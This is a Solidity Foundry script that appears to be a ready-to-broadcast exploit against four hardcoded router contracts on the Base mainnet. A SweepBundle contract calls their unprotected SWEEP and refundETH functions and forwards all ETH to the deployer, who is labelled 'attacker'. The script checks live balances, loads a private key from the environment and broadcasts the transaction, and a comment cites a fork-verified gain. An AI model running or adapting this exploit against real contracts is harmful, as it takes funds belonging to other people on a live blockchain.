// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import "forge-std/Script.sol";

/// @notice Atomically calls the four Base MEVX vulnerable sweep paths and forwards all ETH to recipient.
/// Verified on Base fork at block 77108343: total gain = 1,267,137,709,898,065 wei.
contract SweepBundle {
    address constant R1 = 0x0A0E330AA98C3f45fE33e4d867766d6fE229a8f4;
    address constant R2 = 0x005E39c83E31353C5ADA724BFE6659fD63B78ccf;
    address constant R3 = 0x867d133E6E435FE1c7A3D79A2460BDc0af7d56bC;
    address constant R4 = 0xC4EfB1F5baB8E20779DD09e725FbD35eb838a740;

    constructor(address payable recipient) {
        _sweep(R1, recipient);
        _sweep(R2, recipient);
        (bool ok3,) = R3.call(abi.encodeWithSignature("refundETH()"));
        require(ok3, "R3 refundETH failed");
        (bool ok4,) = R4.call(abi.encodeWithSignature("refundETH()"));
        require(ok4, "R4 refundETH failed");
        uint256 b = address(this).balance;
        if (b > 0) {
            (bool ok,) = recipient.call{value: b}("");
            require(ok, "ETH forward failed");
        }
    }

    function _sweep(address router, address recipient) internal {
        bytes memory commands = hex"04"; // Universal Router SWEEP
        bytes[] memory inputs = new bytes[](1);
        inputs[0] = abi.encode(address(0), recipient, uint256(0));
        (bool ok, bytes memory ret) = router.call(
            abi.encodeWithSelector(bytes4(0xe57eb2b7), commands, inputs, uint128(0), address(0))
        );
        require(ok, string(ret));
    }

    receive() external payable {}
}

contract Ex407Sweep is Script {
    address constant R1 = 0x0A0E330AA98C3f45fE33e4d867766d6fE229a8f4;
    address constant R2 = 0x005E39c83E31353C5ADA724BFE6659fD63B78ccf;
    address constant R3 = 0x867d133E6E435FE1c7A3D79A2460BDc0af7d56bC;
    address constant R4 = 0xC4EfB1F5baB8E20779DD09e725FbD35eb838a740;
    uint256 constant EXPECTED_TOTAL = 1267137709898065;

    function _preflight() internal view returns (uint256 total) {
        require(block.chainid == 8453, "ABORT: chain id != 8453 (Base)");
        require(R1.code.length > 0 && R2.code.length > 0 && R3.code.length > 0 && R4.code.length > 0, "ABORT: target code missing");
        total = R1.balance + R2.balance + R3.balance + R4.balance;
        require(total > 0, "ABORT: all target balances are zero (already swept)");
        require(R1.balance > 0 && R2.balance > 0 && R3.balance > 0 && R4.balance > 0, "ABORT: one or more target balances changed/zero");
    }

    function run() external {
        bool preflightOnly = vm.envOr("EX407_PREFLIGHT_ONLY", false);
        if (preflightOnly) {
            uint256 totalBal = _preflight();
            console2.log("PREFLIGHT OK total_target_balance_wei", totalBal);
            return;
        }
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address attacker = vm.addr(pk);
        uint256 total = _preflight();
        require(total >= EXPECTED_TOTAL, "ABORT: live target balance below pinned expected 1,267,137,709,898,065 wei");
        vm.startBroadcast(pk);
        SweepBundle bundle = new SweepBundle(payable(attacker));
        console2.log("SweepBundle deployed and executed", address(bundle));
        console2.log("expected gain wei", total);
        vm.stopBroadcast();
    }
}
